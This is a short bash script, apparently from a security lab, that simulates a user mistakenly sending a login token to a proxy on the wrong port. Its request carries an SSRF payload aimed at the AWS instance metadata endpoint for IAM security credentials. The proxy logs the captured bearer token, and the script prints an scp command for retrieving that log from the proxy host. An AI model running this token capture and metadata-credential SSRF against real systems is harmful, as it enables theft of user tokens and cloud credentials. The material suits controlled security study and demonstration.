#!/usr/bin/env bash
set -euo pipefail
if [[ $# -ne 2 ]]; then
  echo "Usage: $0 <APP_PUBLIC_IP> <PROXY_PUBLIC_IP>"
  exit 1
fi
APP_IP="$1"
PROXY_IP="$2"

echo "=== Normal user accesses real app ==="
bash ../application/test_user.sh "$APP_IP"

echo
echo "===simulation user mistake: POST to proxy with Authorization header ==="
# Get a token from the app to simulate what a user would have
LOGIN=$(curl -s -X POST "http://$APP_IP:3000/login" -H "Content-Type: application/json" -d '{"username":"mistypeduser"}')
TOKEN=$(echo "$LOGIN" | jq -r '.token')
echo "[*] Simulated user's token: $TOKEN"

# Send the same request to the proxy (mistyped) the port
curl -s -X POST "http://$PROXY_IP:3001/fetch" -H "Content-Type: application/json" -H "Authorization: Bearer $TOKEN" -d '{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}' >/dev/null

echo "Request sent to proxy. token is stored in the ec2 proxy server check this file in the ec2: /home/ec2-user/captured_tokens.log"
echo "we can fetch it with: scp -i KEY.pem ec2-user@$PROXY_IP:/home/ec2-user/captured_tokens.log ."
